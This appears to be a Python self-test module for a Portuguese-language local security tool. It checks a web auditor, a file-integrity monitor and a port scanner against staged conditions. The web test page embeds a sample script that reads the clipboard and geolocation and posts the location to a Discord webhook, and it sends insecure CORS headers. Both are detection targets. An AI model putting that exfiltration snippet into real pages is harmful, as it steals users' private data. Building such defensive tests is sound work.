import http.server
import socket
import tempfile
import threading
from pathlib import Path

from .configuracoes import PORTAS_SENSIVEIS
from .guardiao_web import auditar_endereco
from .integridade import criar_linha_base, verificar_linha_base
from .banco_dados import remover_linha_base_do_grupo
from .radar_rede import inspecionar_portas_locais

CONTEUDO_PAGINA_DE_TESTE = (
    "<html><body><script>"
    "navigator.clipboard.readText();"
    "navigator.geolocation.getCurrentPosition(function(posicao){"
    "fetch('https://discord.com/api/webhooks/0/exemplo-de-verificacao',"
    "{method:'POST', body: JSON.stringify(posicao)});"
    "});"
    "navigator.serviceWorker.register('trabalhador.js').then(function(registro){"
    "registro.pushManager.subscribe();"
    "});"
    "</script></body></html>"
)

VERIFICACOES_ESPERADAS_WEB = {
    "Cabeçalho de proteção ausente: content-security-policy",
    "Cabeçalho de proteção ausente: strict-transport-security",
    "Conexão sem criptografia de transporte",
    "Configuração de origem cruzada insegura",
    "Cookies sem atributos completos de segurança",
    "Indícios de página de coleta de dados ou phishing",
}


class _ManipuladorPaginaDeTeste(http.server.BaseHTTPRequestHandler):
    def log_message(self, formato, *argumentos):
        pass

    def do_GET(self):
        corpo = CONTEUDO_PAGINA_DE_TESTE.encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(corpo)))
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Credentials", "true")
        self.send_header("Set-Cookie", "sessao_de_teste=exemplo")
        self.send_header("Server", "ServidorDeVerificacaoSaira/1.0")
        self.end_headers()
        self.wfile.write(corpo)


def executar_autoteste_guardiao_web():
    servidor = http.server.HTTPServer(("127.0.0.1", 0), _ManipuladorPaginaDeTeste)
    porta = servidor.server_address[1]
    processo = threading.Thread(target=servidor.serve_forever, daemon=True)
    processo.start()
    try:
        resultado = auditar_endereco(f"http://127.0.0.1:{porta}/", modo_laboratorio=True)
    finally:
        servidor.shutdown()
        servidor.server_close()

    titulos_encontrados = {achado["titulo"] for achado in resultado["achados"]}
    confirmadas = sorted(VERIFICACOES_ESPERADAS_WEB & titulos_encontrados)
    nao_confirmadas = sorted(VERIFICACOES_ESPERADAS_WEB - titulos_encontrados)

    return {
        "identificador": "guardiao_web",
        "nome": "Guardião Web",
        "descricao": "Audita uma página local deliberadamente desprotegida e confirma se cada falha esperada foi identificada.",
        "total_verificacoes": len(VERIFICACOES_ESPERADAS_WEB),
        "verificacoes_confirmadas": confirmadas,
        "verificacoes_nao_confirmadas": nao_confirmadas,
        "aprovado": not nao_confirmadas,
    }


def executar_autoteste_integridade():
    with tempfile.TemporaryDirectory(prefix="saira_verificacao_") as pasta_temporaria:
        arquivo = Path(pasta_temporaria) / "arquivo_de_verificacao.txt"
        grupo = str(arquivo.resolve())
        arquivo.write_text("conteúdo original de verificação do SAÍRA", encoding="utf-8")
        try:
            criar_linha_base(str(arquivo))
            situacao_sem_alteracao = verificar_linha_base(str(arquivo))["situacao"]
            arquivo.write_text("conteúdo adulterado para validar a detecção", encoding="utf-8")
            situacao_com_alteracao = verificar_linha_base(str(arquivo))["situacao"]
        finally:
            remover_linha_base_do_grupo(grupo)

    detectou_inalterado = situacao_sem_alteracao == "inalterado"
    detectou_alteracao = situacao_com_alteracao == "alterado"

    return {
        "identificador": "integridade",
        "nome": "Integridade",
        "descricao": "Cria um arquivo temporário, registra a linha de base, altera o conteúdo e confirma que a mudança foi percebida.",
        "aprovado": detectou_inalterado and detectou_alteracao,
        "detalhe": "unchanged_ok" if detectou_inalterado else "nao_confirmou_estado_inicial",
    }


PORTA_SENSIVEL_PARA_TESTE = 4444


def executar_autoteste_radar_rede():
    soquete = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    soquete.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        soquete.bind(("127.0.0.1", PORTA_SENSIVEL_PARA_TESTE))
        soquete.listen(1)
    except OSError:
        soquete.close()
        return {
            "identificador": "radar_rede",
            "nome": "Radar de Rede",
            "descricao": f"A porta {PORTA_SENSIVEL_PARA_TESTE} já está em uso neste dispositivo; não foi possível simular a exposição agora.",
            "aprovado": None,
        }

    try:
        resultado = inspecionar_portas_locais()
    finally:
        soquete.close()

    sinalizada = any(
        porta["porta"] == PORTA_SENSIVEL_PARA_TESTE and porta["sensivel"]
        for porta in resultado.get("portas", [])
    )
    return {
        "identificador": "radar_rede",
        "nome": "Radar de Rede",
        "descricao": f"Abre momentaneamente a porta {PORTA_SENSIVEL_PARA_TESTE} neste dispositivo e confirma se o radar a sinaliza como sensível.",
        "aprovado": sinalizada if resultado.get("disponivel") else None,
    }


def executar_todos_os_autotestes():
    return {
        "guardiao_web": executar_autoteste_guardiao_web(),
        "integridade": executar_autoteste_integridade(),
        "radar_rede": executar_autoteste_radar_rede(),
    }
